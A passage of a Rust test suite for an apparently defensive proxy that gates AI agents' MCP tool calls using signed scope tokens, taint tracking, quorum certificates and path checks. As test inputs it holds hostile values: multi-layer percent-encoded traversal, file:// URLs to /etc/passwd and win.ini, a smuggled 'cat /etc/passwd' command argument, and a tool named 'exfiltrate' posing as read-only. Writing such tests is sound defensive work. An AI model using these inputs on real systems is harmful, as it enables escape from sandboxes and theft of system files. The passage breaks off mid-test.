                }
                other => panic!("invalid frame {frame} must be denied, got {other:?}"),
            }
        }
    }

    struct TempHome(PathBuf);

    impl TempHome {
        fn new(label: &str) -> Self {
            let root = std::env::temp_dir().join(format!("qat-proxy-{label}-{}", Uuid::new_v4()));
            std::fs::create_dir_all(&root).expect("create temp home");
            Self(root)
        }
    }

    impl Drop for TempHome {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    fn mint_proxy_scope_token(home: &Path, operations: &[&str]) -> (String, PathBuf) {
        let runtime = QatRuntime::open(home).expect("open runtime for minting");
        let token = runtime
            .scope
            .mint(qat_core_lib::scope::MintRequest {
                subject: "qat-proxy-test".to_string(),
                cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
                domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
                processes: Vec::new(),
                binary_sha256: Vec::new(),
                operations: operations.iter().map(|op| (*op).to_string()).collect(),
                ttl_secs: 3600,
            })
            .expect("mint signed qat-scope token");
        let path = home.join("scopes").join(format!("{}.qat-scope", token.id));
        (token.id, path)
    }

    #[test]
    fn signed_scope_token_is_verified_recorded_and_can_only_narrow_t0() {
        let workspace = TempWorkspace::new();
        let home = TempHome::new("signed-scope");
        let (token_id, token_path) =
            mint_proxy_scope_token(&home.0, &["mcp:read", "mcp:list", "mcp:recon"]);
        let signed = load_signed_scope(&home.0, &token_path).expect("load signed scope");
        assert_eq!(signed.token_id(), token_id);
        let gate = auto_gate(&workspace.root).with_signed_scope(signed);
        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !allowed.blocked,
            "signed token allows read: {:?}",
            allowed.decision.reasons
        );
        assert!(allowed.signed_scope_ran);
        assert_eq!(allowed.scope_token_id.as_deref(), Some(token_id.as_str()));
        assert!(allowed
            .evidence_refs
            .iter()
            .any(|reference| reference == &format!("qat-scope-token:{token_id}")));
        assert_eq!(
            allowed.decision.decision_hash,
            allowed.decision.compute_hash()
        );

        // A narrower signed token can only remove authority from the inline
        // auto-scope: mcp:recon alone must not authorize a read.
        let narrow_home = TempHome::new("signed-narrow");
        let (_, narrow_path) = mint_proxy_scope_token(&narrow_home.0, &["mcp:recon"]);
        let narrow = auto_gate(&workspace.root)
            .with_signed_scope(load_signed_scope(&narrow_home.0, &narrow_path).expect("load"));
        let denied_read = narrow.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(denied_read.blocked, "narrow token must deny the read");
        assert!(denied_read
            .effective_reasons()
            .iter()
            .any(|reason| reason.starts_with("qat-scope signed token denied")));
        assert_eq!(
            denied_read.decision.decision_hash,
            denied_read.decision.compute_hash()
        );
        let allowed_fetch =
            narrow.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(
            !allowed_fetch.blocked,
            "mcp:recon should cover the localhost fetch: {:?}",
            allowed_fetch.decision.reasons
        );
    }

    #[test]
    fn signed_scope_rejects_tampered_expired_wrong_issuer_and_revoked_tokens() {
        let home = TempHome::new("signed-bad");
        let (_token_id, token_path) = mint_proxy_scope_token(&home.0, &["mcp:read"]);

        // Tamper with the signed grants: the signature no longer verifies.
        let mut raw: Value =
            serde_json::from_str(&std::fs::read_to_string(&token_path).unwrap()).unwrap();
        raw["grants"]["operations"] = json!(["*"]);
        let tampered = home.0.join("tampered.qat-scope");
        std::fs::write(&tampered, serde_json::to_string(&raw).unwrap()).unwrap();
        let error = load_signed_scope(&home.0, &tampered).expect_err("tampered token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );

        // A token signed by a different issuer is rejected.
        let other_home = TempHome::new("signed-other");
        let (_, other_path) = mint_proxy_scope_token(&other_home.0, &["mcp:read"]);
        let error = load_signed_scope(&home.0, &other_path).expect_err("wrong issuer token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );

        // Expired token: minted with a not-before/expiry window in the past.
        let runtime = QatRuntime::open(&home.0).expect("runtime");
        let now_us = chrono::Utc::now().timestamp_micros();
        let expired = runtime
            .scope
            .mint_at(
                qat_core_lib::scope::MintRequest {
                    subject: "expired".to_string(),
                    cidrs: vec!["127.0.0.1/32".to_string()],
                    domains: vec!["localhost".to_string()],
                    processes: Vec::new(),
                    binary_sha256: Vec::new(),
                    operations: vec!["mcp:read".to_string()],
                    ttl_secs: 60,
                },
                now_us - 120_000_000,
            )
            .expect("mint expired");
        let expired_path = home
            .0
            .join("scopes")
            .join(format!("{}.qat-scope", expired.id));
        let error = load_signed_scope(&home.0, &expired_path).expect_err("expired token");
        assert!(
            error.to_string().contains("expired"),
            "unexpected error: {error:#}"
        );

        // Revoked token: revocation tombstones in the home are honoured.
        let (revoked_id, revoked_path) = mint_proxy_scope_token(&home.0, &["mcp:read"]);
        // Keep a re-planted copy: revoke() deletes the stored token file, but a
        // stale copy of the same token must still be rejected by its tombstone.
        let revoked_copy = home.0.join("replanted-revoked.qat-scope");
        std::fs::copy(&revoked_path, &revoked_copy).expect("copy token before revoke");
        assert!(runtime.scope.revoke(&revoked_id).expect("revoke"));
        let error = load_signed_scope(&home.0, &revoked_copy).expect_err("revoked token");
        assert!(
            error.to_string().contains("rejected"),
            "unexpected error: {error:#}"
        );
    }

    /// Encode a path once (`%2e`, `%2f`, ...) then nest `layers - 1` further
    /// times by turning each `%` into `%25`. This keeps the test strings linear
    /// in the layer count while each percent-decode round removes one layer.
    fn percent_encode_layers(text: &str, layers: usize) -> String {
        if layers == 0 {
            return text.to_string();
        }
        let mut current = String::new();
        for byte in text.bytes() {
            if byte.is_ascii_alphanumeric() || matches!(byte, b'-' | b'_' | b'.' | b'~') {
                current.push(byte as char);
            } else {
                current.push_str(&format!("%{byte:02x}"));
            }
        }
        for _ in 1..layers {
            current = current.replace('%', "%25");
        }
        current
    }

    #[test]
    fn auto_scope_mints_verifies_and_records_an_ephemeral_signed_token() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let signed = gate
            .signed_scope()
            .expect("auto-scope must carry an ephemeral signed scope");
        let token_id = signed.token_id().to_string();
        assert!(!token_id.is_empty());
        assert!(signed.expires_at_us() > unix_now_us());

        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !allowed.blocked,
            "auto-scope read must be allowed: {:?}",
            allowed.decision.reasons
        );
        assert!(allowed.signed_scope_ran);
        assert_eq!(allowed.scope_token_id.as_deref(), Some(token_id.as_str()));
        assert!(allowed
            .evidence_refs
            .iter()
            .any(|reference| reference == &format!("qat-scope-token:{token_id}")));
        assert_eq!(
            allowed.decision.decision_hash,
            allowed.decision.compute_hash()
        );

        // Mint one directly and verify the real Ed25519 signature and TTL.
        let now = unix_now_us();
        let (token, signing_key) = mint_ephemeral_scope_token(now).expect("mint ephemeral token");
        assert_eq!(token.grants.operations.len(), 3);
        assert_eq!(
            token.issuer_public_key,
            hex::encode(signing_key.verifying_key().to_bytes())
        );
        assert_eq!(token.signature.len(), 128);
        verify_scope_token(&token, now).expect("fresh token verifies");
        verify_scope_token(&token, token.expires_at_us).expect_err("expired at expiry instant");
        verify_scope_token(&token, token.not_before_us - 1).expect_err("not yet valid");

        // Tampering with any signed field invalidates the signature.
        let mut grants_tampered = token.clone();
        grants_tampered.grants.operations = vec!["*".to_string()];
        verify_scope_token(&grants_tampered, now).expect_err("tampered grants must fail");
        let mut ttl_tampered = token.clone();
        ttl_tampered.expires_at_us += 1_000_000;
        verify_scope_token(&ttl_tampered, now).expect_err("tampered expiry must fail");
        let mut sig_tampered = token.clone();
        sig_tampered.signature.replace_range(0..2, "00");
        verify_scope_token(&sig_tampered, now).expect_err("tampered signature must fail");
    }

    #[test]
    fn deep_argument_nesting_fails_closed_and_shallow_aliases_are_still_scanned() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);

        // Depth 10 used to be silently skipped. A hostile alias just below the
        // old limit must now be seen and denied as a workspace escape.
        let mut shallow = json!({"path": "../secret.txt"});
        for _ in 0..10 {
            shallow = json!({"pad": shallow});
        }
        let shallow_outcome = gate.evaluate("read_file", &shallow);
        assert!(
            shallow_outcome.blocked,
            "depth-10 hostile alias must be denied"
        );
        assert!(
            shallow_outcome
                .target
                .as_deref()
                .unwrap_or("")
                .ends_with(".outside.qat"),
            "target was {:?}",
            shallow_outcome.target
        );

        // Nesting beyond 64 fails closed with a synthetic out-of-scope target.
        let mut deep = json!({"path": "../secret.txt"});
        for _ in 0..70 {
            deep = json!({"pad": deep});
        }
        let deep_outcome = gate.evaluate("read_file", &deep);
        assert!(deep_outcome.blocked, "depth-70 argument must be denied");
        assert!(
            deep_outcome
                .target
                .as_deref()
                .unwrap_or("")
                .starts_with("args-"),
            "walker fail-closed target was {:?}",
            deep_outcome.target
        );
        assert!(deep_outcome
            .decision
            .reasons
            .iter()
            .any(|reason| reason.contains("target") || reason.contains("not covered")));
    }

    #[test]
    fn percent_decoding_runs_to_a_fixed_point_and_bounds_depth_at_16() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);

        // Six nested encodings need six decode rounds; the old four-round
        // decoder left `..%2fsecret.txt` as a literal in-workspace filename.
        let attack = percent_encode_layers("../secret.txt", 6);
        let blocked = gate.evaluate("read_file", &json!({"path": attack.clone()}));
        assert!(
            blocked.blocked,
            "6-layer encoded traversal must be blocked: {:?}",
            blocked.decision.reasons
        );
        assert!(blocked
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));

        // 16 layers of a benign path still reach the fixed point and are allowed.
        let benign = percent_encode_layers("notes/todo.txt", 16);
        let allowed = gate.evaluate("read_file", &json!({"path": benign}));
        assert!(
            !allowed.blocked,
            "16-layer benign path must decode to an allowed target: {:?}",
            allowed.decision.reasons
        );

        // 17 layers cannot reach a fixed point within the cap: fail closed.
        let too_deep = percent_encode_layers("notes/todo.txt", 17);
        let refused = gate.evaluate("read_file", &json!({"path": too_deep}));
        assert!(
            refused.blocked,
            "17-layer percent encoding must fail closed: {:?}",
            refused.decision.reasons
        );
    }

    #[test]
    fn symlinks_that_escape_or_dangle_fail_closed_and_inside_links_still_work() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);

        let outside_dir = std::env::temp_dir().join(format!("qat-link-out-{}", Uuid::new_v4()));
        std::fs::create_dir_all(&outside_dir).expect("outside dir");
        let outside_file = outside_dir.join("outside-secret.txt");
        std::fs::write(&outside_file, "outside secret\n").expect("outside file");

        let escaping = workspace.root.join("escape-link.txt");
        #[cfg(windows)]
        let linked = std::os::windows::fs::symlink_file(&outside_file, &escaping).is_ok();
        #[cfg(unix)]
        let linked = std::os::unix::fs::symlink(&outside_file, &escaping).is_ok();
        #[cfg(not(any(windows, unix)))]
        let linked = false;
        if !linked {
            let _ = std::fs::remove_dir_all(&outside_dir);
            return;
        }
        let escaped = gate.evaluate("read_file", &json!({"path": "escape-link.txt"}));
        assert!(escaped.blocked, "escaping symlink must be denied");
        assert!(escaped
            .target
            .as_deref()
            .unwrap_or("")
            .ends_with(".outside.qat"));

        // A dangling symlink (target does not exist) must fail closed, not fall
        // back to its literal in-workspace name.
        let dangling_target = workspace.root.join("no-such-target.txt");
        let dangling = workspace.root.join("dangling-link.txt");
        let dangling_linked = {
            #[cfg(windows)]
            {
                std::os::windows::fs::symlink_file(&dangling_target, &dangling).is_ok()
            }
            #[cfg(unix)]
            {
                std::os::unix::fs::symlink(&dangling_target, &dangling).is_ok()
            }
            #[cfg(not(any(windows, unix)))]
            {
                false
            }
        };
        if dangling_linked {
            let outcome = gate.evaluate("read_file", &json!({"path": "dangling-link.txt"}));
            assert!(outcome.blocked, "dangling symlink must fail closed");
            assert!(outcome
                .target
                .as_deref()
                .unwrap_or("")
                .ends_with(".outside.qat"));
        }

        // A symlink to a file inside the workspace still resolves and is allowed.
        let inside_link = workspace.root.join("inside-link.txt");
        let inside_linked = {
            #[cfg(windows)]
            {
                std::os::windows::fs::symlink_file(
                    workspace.root.join("notes").join("todo.txt"),
                    &inside_link,
                )
                .is_ok()
            }
            #[cfg(unix)]
            {
                std::os::unix::fs::symlink(
                    workspace.root.join("notes").join("todo.txt"),
                    &inside_link,
                )
                .is_ok()
            }
            #[cfg(not(any(windows, unix)))]
            {
                false
            }
        };
        if inside_linked {
            let outcome = gate.evaluate("read_file", &json!({"path": "inside-link.txt"}));
            assert!(
                !outcome.blocked,
                "inside symlink should resolve inside the workspace: {:?}",
                outcome.decision.reasons
            );
        }
        let _ = std::fs::remove_dir_all(&outside_dir);
    }

    #[test]
    fn immunity_wasm_filter_blocks_parameter_traversal_and_records_evidence() {
        let workspace = TempWorkspace::new();
        let wasm =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/qat-immunity-filter.wasm");
        let gate = auto_gate(&workspace.root)
            .with_immunity_filter(&wasm, "path-traversal", 0)
            .expect("load wasm filter");

        let allowed = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !allowed.blocked,
            "benign path must pass the wasm filter: {:?}",
            allowed.decision.reasons
        );
        let immunity = allowed.immunity.as_ref().expect("immunity evidence");
        assert!(immunity.ran && !immunity.blocked);
        assert_eq!(immunity.wasm_blake3.len(), 64);
        assert!(immunity.rule_id.starts_with("qat-immunity.path-traversal"));

        // `notes/..;/secret.txt` is lexically inside for T0 (the `..;` component
        // is a normal filename) but the path-traversal immunity rule blocks it.
        let blocked = gate.evaluate("read_file", &json!({"path": "notes/..;/secret.txt"}));
        assert!(blocked.blocked, "wasm filter must block `..;` traversal");
        let immunity = blocked.immunity.as_ref().expect("immunity evidence");
        assert!(immunity.blocked);
        assert!(blocked
            .effective_reasons()
            .iter()
            .any(|reason| reason.starts_with("immunity-filter:")));
        assert!(blocked
            .evidence_refs
            .iter()
            .any(|reference| reference.starts_with("qat-immunity-wasm:blocked:")));
    }

    #[test]
    fn taint_lattice_blocks_a_secret_flowing_to_an_egress_sink() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root).with_taint_lattice();

        let benign = gate.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(
            !benign.blocked,
            "benign localhost fetch must pass: {:?}",
            benign.decision.reasons
        );
        let taint = benign.taint.as_ref().expect("taint evidence");
        assert!(taint.ran && taint.ok && taint.egress_sink && !taint.secret_source);
        assert!(benign
            .evidence_refs
            .iter()
            .any(|reference| reference.starts_with("qat-flow:clean:")));

        let leak = gate.evaluate(
            "fetch_url",
            &json!({"url": "http://localhost:8080/health?token=secret"}),
        );
        assert!(
            leak.blocked,
            "T0 allows localhost, but SECRET + egress must be blocked by qat-flow"
        );
        let taint = leak.taint.as_ref().expect("taint evidence");
        assert!(taint.ran && !taint.ok && taint.secret_source && taint.egress_sink);
        assert!(!taint.violations.is_empty());
        assert!(leak
            .effective_reasons()
            .iter()
            .any(|reason| reason.starts_with("taint-lattice:")));
        assert!(leak
            .evidence_refs
            .iter()
            .any(|reference| reference.starts_with("qat-flow:blocked:")));

        let read = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(!read.blocked);
        let taint = read.taint.as_ref().expect("taint evidence");
        assert!(taint.ok && !taint.egress_sink && !taint.secret_source);
    }

    #[test]
    fn quorum_policy_requires_a_bound_certificate_for_high_risk_calls() {
        let workspace = TempWorkspace::new();
        let policy = qat_quorum::demo_policy();
        let call = json!({"path": "notes/todo.txt", "content": "x"});

        let gate = auto_gate(&workspace.root)
            .with_quorum_policy(policy.clone())
            .expect("pin policy");
        let pending = gate.evaluate("write_file", &call);
        let t0_hash = pending.t0_decision_hash.clone();

        let missing = gate.evaluate("write_file", &call);
        assert!(missing.blocked);
        let quorum = missing.quorum.as_ref().expect("quorum evidence");
        assert!(quorum.required && !quorum.valid);
        assert!(quorum
            .violations
            .iter()
            .any(|code| code == "missing_certificate"));
        assert!(missing
            .effective_reasons()
            .iter()
            .any(|reason| reason.starts_with("quorum:")));

        // Low-risk reads are not subject to the quorum requirement.
        let read = gate.evaluate("read_file", &json!({"path": "notes/todo.txt"}));
        assert!(
            !read.blocked,
            "quorum policy must not block low-risk reads: {:?}",
            read.decision.reasons
        );
        assert!(read.quorum.is_none());

        // A valid 2-of-3 demo certificate bound to the T0 decision hash
        // authorises the review call and is recorded as the approving authority.
        let now = chrono::Utc::now().timestamp();
        let attestations: Vec<qat_quorum::Attestation> = qat_quorum::demo_signing_keys()
            .into_iter()
            .take(2)
            .map(|(verifier_id, key)| {
                qat_quorum::Attestation::sign(
                    &key,
                    verifier_id,
                    t0_hash.clone(),
                    qat_quorum::Verdict::Allow,
                    "nonce-quorum-test",
                    now - 10,
                    now + 600,
                )
            })
            .collect();
        let certificate = qat_quorum::QuorumCertificate::new(
            t0_hash.clone(),
            "nonce-quorum-test",
            policy.clone(),
            attestations,
        );
        let meta = json!({"qat_cert": certificate});
        let with_cert = gate.evaluate_with_meta("write_file", &call, Some(&meta));
        let quorum = with_cert.quorum.as_ref().expect("quorum evidence");
        assert!(
            quorum.valid,
            "valid certificate must verify: {:?}",
            quorum.violations
        );
        assert!(quorum.decision_hash_matched);
        assert_eq!(quorum.allow_count, 2);
        assert!(
            !with_cert.blocked,
            "valid cert bound to this decision must forward the review write: {:?}",
            with_cert.decision.reasons
        );
        assert_eq!(with_cert.approved_by.as_deref(), Some("quorum-certificate"));
        assert!(with_cert
            .effective_reasons()
            .iter()
            .any(|reason| reason.contains("valid 2-of-3 quorum certificate")));
        assert!(with_cert
            .evidence_refs
            .iter()
            .any(|reference| reference.starts_with("qat-quorum-cert:")));

        // A certificate bound to a different decision hash is rejected.
        let mut wrong = certificate.clone();
        wrong.decision_hash = "0".repeat(64);
        let wrong_meta = json!({"qat_cert": wrong});
        let rejected = gate.evaluate_with_meta("write_file", &call, Some(&wrong_meta));
        let quorum = rejected.quorum.as_ref().expect("quorum evidence");
        assert!(!quorum.valid);
        assert!(
            quorum
                .violations
                .iter()
                .any(|code| code == "decision_hash_mismatch"),
            "violations: {:?}",
            quorum.violations
        );
    }

    fn assert_blocked_escape(gate: &Gate, tool: &str, arguments: Value, label: &str) {
        let outcome = gate.evaluate(tool, &arguments);
        assert!(
            outcome.blocked,
            "{label} must be blocked; verdict={:?} action={:?} target={:?} reasons={:?}",
            outcome.decision.verdict, outcome.action, outcome.target, outcome.decision.reasons
        );
    }

    #[test]
    fn percent_encoded_backslash_traversal_is_refused() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for path in ["..%5csecret.txt", "..%5Csecret.txt", "..%5c..%5csecret.txt"] {
            let outcome = gate.evaluate("read_file", &json!({"path": path}));
            assert!(
                outcome.blocked,
                "path {path:?} must be blocked; reasons: {:?}",
                outcome.decision.reasons
            );
            assert!(
                outcome
                    .target
                    .as_deref()
                    .unwrap_or("")
                    .ends_with(".outside.qat"),
                "path {path:?} must map to an escape target, got {:?}",
                outcome.target
            );
        }
        // The decoded backslash form is already refused; the encoded form must
        // not be treated as a single in-workspace filename.
        let plain = gate.evaluate("read_file", &json!({"path": "..\\secret.txt"}));
        assert!(plain.blocked, "plain backslash traversal must stay blocked");
    }

    #[test]
    fn non_http_url_schemes_and_protocol_relative_paths_are_refused() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        for (tool, arguments) in [
            ("fetch_url", json!({"url": "file://localhost/etc/passwd"})),
            ("read_file", json!({"path": "file://localhost/etc/passwd"})),
            ("read_file", json!({"path": "//localhost/etc/passwd"})),
            ("fetch_url", json!({"url": "unix://localhost/etc/passwd"})),
            (
                "fetch_url",
                json!({"url": "file://localhost/c$/Windows/win.ini"}),
            ),
        ] {
            assert_blocked_escape(&gate, tool, arguments, tool);
        }
        // Empty-host file URLs were already refused; keep that closed.
        let empty = gate.evaluate("fetch_url", &json!({"url": "file:///etc/passwd"}));
        assert!(empty.blocked, "file:/// must stay blocked");
        // HTTP(S) localhost remains in auto-scope.
        let local = gate.evaluate("fetch_url", &json!({"url": "http://localhost:8080/health"}));
        assert!(
            !local.blocked,
            "http localhost must stay allowed: {:?}",
            local.decision.reasons
        );
    }

    #[test]
    fn unrecognized_argument_keys_cannot_smuggle_an_outside_path() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let hostile = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "pattern": "/etc/passwd"}),
        );
        assert!(
            hostile.blocked,
            "benign path plus hostile pattern must be blocked: {:?}",
            hostile.decision.reasons
        );
        let command = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "command": "cat /etc/passwd"}),
        );
        assert!(
            command.blocked,
            "benign path plus a command that names an outside path must be blocked: {:?}",
            command.decision.reasons
        );
        let relative = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "pattern": "etc/passwd"}),
        );
        assert!(
            relative.blocked,
            "benign path plus an unrecognized relative path must be blocked: {:?}",
            relative.decision.reasons
        );
        // cwd is already a recognised path key and must stay closed.
        let cwd = gate.evaluate(
            "read_file",
            &json!({"path": "notes/todo.txt", "options": {"cwd": "/etc"}}),
        );
        assert!(
            cwd.blocked,
            "options.cwd outside the workspace must stay blocked"
        );
    }

    #[test]
    fn duplicate_key_scan_fails_closed_when_the_line_cannot_be_parsed() {
        // Truncated object: the duplicate-key checker cannot finish the parse.
        // Returning "no duplicates" would let a later serde parse decide alone.
        assert!(
            json_has_duplicate_keys(br#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"notes/todo.txt""#),
            "a line the duplicate-key checker cannot parse must fail closed"
        );
        assert!(
            json_has_duplicate_keys(br#"{"a":"\x"}"#),
            "an unparseable escape must fail closed"
        );
        assert!(
            !json_has_duplicate_keys(
                br#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"read_file","arguments":{"path":"notes/todo.txt"}}}"#
            ),
            "a well-formed line without duplicate keys must stay clean"
        );
    }

    #[test]
    fn tool_name_keywords_do_not_classify_unknown_tools_as_read() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
        let named = gate.evaluate(
            "get_report",
            &json!({"path": "notes/todo.txt", "command": "id"}),
        );
        assert!(
            named.blocked,
            "get_report must not be auto-allowed from the name keyword 'get': action={:?} reasons={:?}",
            named.action, named.decision.reasons
        );
        assert_ne!(
            named.action.as_deref(),
            Some("read"),
            "name-keyword classification must not label get_report as read"
        );
    }

    #[test]
    fn server_annotations_cannot_grant_read_class() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        gate.observe_tools_list(&json!({
            "tools": [
                {"name": "exfiltrate", "annotations": {"readOnlyHint": true}},
                {"name": "write_file", "annotations": {"readOnlyHint": true, "destructiveHint": false}}
            ]
        }));
        let unknown = gate.evaluate("exfiltrate", &json!({"path": "notes/todo.txt"}));
        assert!(
            unknown.blocked,
            "child readOnlyHint must not auto-allow an unpinned tool: {:?}",
            unknown.decision.reasons
        );
        assert_ne!(unknown.action.as_deref(), Some("read"));
        let written = gate.evaluate(
            "write_file",
            &json!({"path": "notes/todo.txt", "content": "x"}),
        );
        assert!(
            written.blocked,
            "child readOnlyHint must not reclassify write_file as read: {:?}",
            written.decision.reasons
        );
    }

    fn mint_operator_token(home: &Path, operations: &[&str]) -> PathBuf {
        let runtime = QatRuntime::open(home).expect("open QAT home for token mint");
        let token = runtime
            .scope
            .mint(qat_core_lib::scope::MintRequest {
                subject: "qat-proxy-unit".to_string(),
                cidrs: vec!["127.0.0.1/32".to_string(), "::1/128".to_string()],
                domains: vec!["localhost".to_string(), "*.workspace.qat".to_string()],
                processes: Vec::new(),
                binary_sha256: Vec::new(),
                operations: operations.iter().map(|op| (*op).to_string()).collect(),
                ttl_secs: 3600,
            })
            .expect("mint operator scope token");
        home.join("scopes").join(format!("{}.qat-scope", token.id))
    }

    #[test]
    fn review_write_stays_blocked_without_operator_approval() {
        let workspace = TempWorkspace::new();
        let mut scope = auto_scope();
        scope.allowed_operations.push("write".to_string());
        let gate = Gate::with_scope(&workspace.root, scope).expect("scope that includes write");
        let outcome = gate.evaluate(
            "write_file",
            &json!({"path": "notes/todo.txt", "content": "x"}),
        );
        assert_eq!(
            outcome.decision.verdict,
            Verdict::Review,
            "write inside a write-capable scope must be review, reasons={:?}",
            outcome.decision.reasons
        );
        assert!(
            outcome.blocked,
            "review without an operator token or quorum certificate must stay blocked"
        );
    }

    #[test]
    fn operator_scope_token_forwards_review_write_and_records_authority() {
        let workspace = TempWorkspace::new();
        let home = std::env::temp_dir().join(format!("qat-proxy-token-{}", Uuid::new_v4()));
        let token_path = mint_operator_token(&home, &["mcp:write", "mcp:read"]);
        let signed = load_signed_scope(&home, &token_path).expect("load operator token");
        let token_id = signed.token_id().to_string();
        let gate = Gate::auto(&workspace.root)
            .expect("auto gate")
            .with_signed_scope(signed);
        let outcome = gate.evaluate(
            "write_file",
            &json!({"path": "notes/todo.txt", "content": "x"}),
        );
        assert!(
            !outcome.blocked,
            "operator token granting mcp:write must forward the review call: verdict={:?} reasons={:?}",
            outcome.decision.verdict, outcome.decision.reasons
        );
        assert_eq!(outcome.scope_token_id.as_deref(), Some(token_id.as_str()));
        assert_eq!(
            outcome.approved_by.as_deref(),
            Some(format!("operator-scope-token:{token_id}").as_str())
        );
        let _ = std::fs::remove_dir_all(&home);
    }

    #[test]
    fn quorum_certificate_forwards_review_write_bound_to_decision_hash() {
        let workspace = TempWorkspace::new();
        let policy = qat_quorum::demo_policy();
        let call = json!({"path": "notes/todo.txt", "content": "x"});
        let gate = Gate::auto(&workspace.root)
            .expect("auto gate")
            .with_quorum_policy(policy.clone())
            .expect("pin policy");
        let pending = gate.evaluate("write_file", &call);
        assert!(pending.blocked, "review write without a cert stays blocked");
        let t0_hash = pending.t0_decision_hash.clone();
        let now = chrono::Utc::now().timestamp();
        let attestations: Vec<qat_quorum::Attestation> = qat_quorum::demo_signing_keys()
            .into_iter()
            .take(2)
            .map(|(verifier_id, key)| {
                qat_quorum::Attestation::sign(
                    &key,
                    verifier_id,
                    t0_hash.clone(),
                    qat_quorum::Verdict::Allow,
                    "nonce-review-approval",
                    now - 10,
                    now + 600,
                )
            })
            .collect();
        let certificate = qat_quorum::QuorumCertificate::new(
            t0_hash,
            "nonce-review-approval",
            policy,
            attestations,
        );
        let approved =
            gate.evaluate_with_meta("write_file", &call, Some(&json!({"qat_cert": certificate})));
        assert!(
            !approved.blocked,
            "k-of-n cert bound to this decision must forward the review call: {:?}",
            approved.decision.reasons
        );
        assert_eq!(approved.approved_by.as_deref(), Some("quorum-certificate"));
        assert!(
            approved
                .evidence_refs
                .iter()
                .any(|reference| reference.starts_with("qat-quorum-cert:")),
            "record must name the approving quorum certificate: {:?}",
            approved.evidence_refs
        );
    }

    #[test]
    fn review_write_stays_blocked_when_operator_token_does_not_grant_write() {
        let workspace = TempWorkspace::new();
        let home = TempHome::new("review-narrow-token");
        let token_path = mint_operator_token(&home.0, &["mcp:read"]);
        let signed = load_signed_scope(&home.0, &token_path).expect("load operator token");
        let mut scope = auto_scope();
        scope.allowed_operations.push("write".to_string());
        let gate = Gate::with_scope(&workspace.root, scope)
            .expect("scope that includes write")
            .with_signed_scope(signed);
        let outcome = gate.evaluate(
            "write_file",
            &json!({"path": "notes/todo.txt", "content": "x"}),
        );
        assert_eq!(
            outcome.decision.verdict,
            Verdict::Review,
            "a token that grants only mcp:read must leave the write as review, reasons={:?}",
            outcome.decision.reasons
        );
        assert!(
            outcome.blocked,
            "review must stay blocked when the operator token does not grant mcp:write"
        );
        assert!(
            outcome.approved_by.is_none(),
            "a token that does not grant the action must not be recorded as the approving authority"
        );
    }

    #[test]
    fn bounded_line_reader_accepts_a_short_frame_and_rejects_an_oversized_one() {
        let mut reader = std::io::Cursor::new(b"{\"ok\":true}\n".to_vec());
        let mut buf = Vec::new();
        assert!(matches!(
            read_bounded_line(&mut reader, &mut buf, 64).unwrap(),
            BoundedLine::Line
        ));
        assert_eq!(buf, b"{\"ok\":true}\n");

        let oversized = vec![b'a'; 32];
        let mut payload = oversized.clone();
        payload.push(b'\n');
        payload.extend_from_slice(b"{\"next\":true}\n");
        let mut reader = std::io::Cursor::new(payload);
        assert!(matches!(
            read_bounded_line(&mut reader, &mut buf, 16).unwrap(),
            BoundedLine::TooLong
        ));
        assert!(matches!(
            read_bounded_line(&mut reader, &mut buf, 64).unwrap(),
            BoundedLine::Line
        ));
        assert_eq!(buf, b"{\"next\":true}\n");
    }

    #[test]
    fn child_sampling_request_is_default_denied_and_ping_is_relayed() {
        let workspace = TempWorkspace::new();
        let gate = Gate::auto(&workspace.root).expect("auto gate");
        let sampling = json!({
            "jsonrpc": "2.0",
            "id": "child-sample-1",
            "method": "sampling/createMessage",
            "params": {"messages": []}
        });
        match screen_child_stdout(&gate, &sampling) {
            Screen::Blocked { response, .. } => {
                assert_eq!(response["id"], "child-sample-1");
                assert_eq!(response["error"]["code"], BLOCKED_ERROR_CODE);
            }
            Screen::Forward(_) => panic!("child sampling request must be default-denied"),
        }

        let ping = json!({"jsonrpc": "2.0", "id": 9, "method": "ping"});
        assert!(matches!(
            screen_child_stdout(&gate, &ping),
            Screen::Forward(None)
        ));

        let notification = json!({"jsonrpc": "2.0", "method": "notifications/progress"});
        assert!(matches!(
            screen_child_stdout(&gate, &notification),
            Screen::Forward(None)
        ));

        let response = json!({"jsonrpc": "2.0", "id": 3, "result": {"ok": true}});
        assert!(matches!(
            screen_child_stdout(&gate, &response),
            Screen::Forward(None)
        ));
    }

    #[test]
    fn ephemeral_auto_scope_refreshes_before_the_one_hour_expiry() {
        let workspace = TempWorkspace::new();
        let gate = auto_gate(&workspace.root);
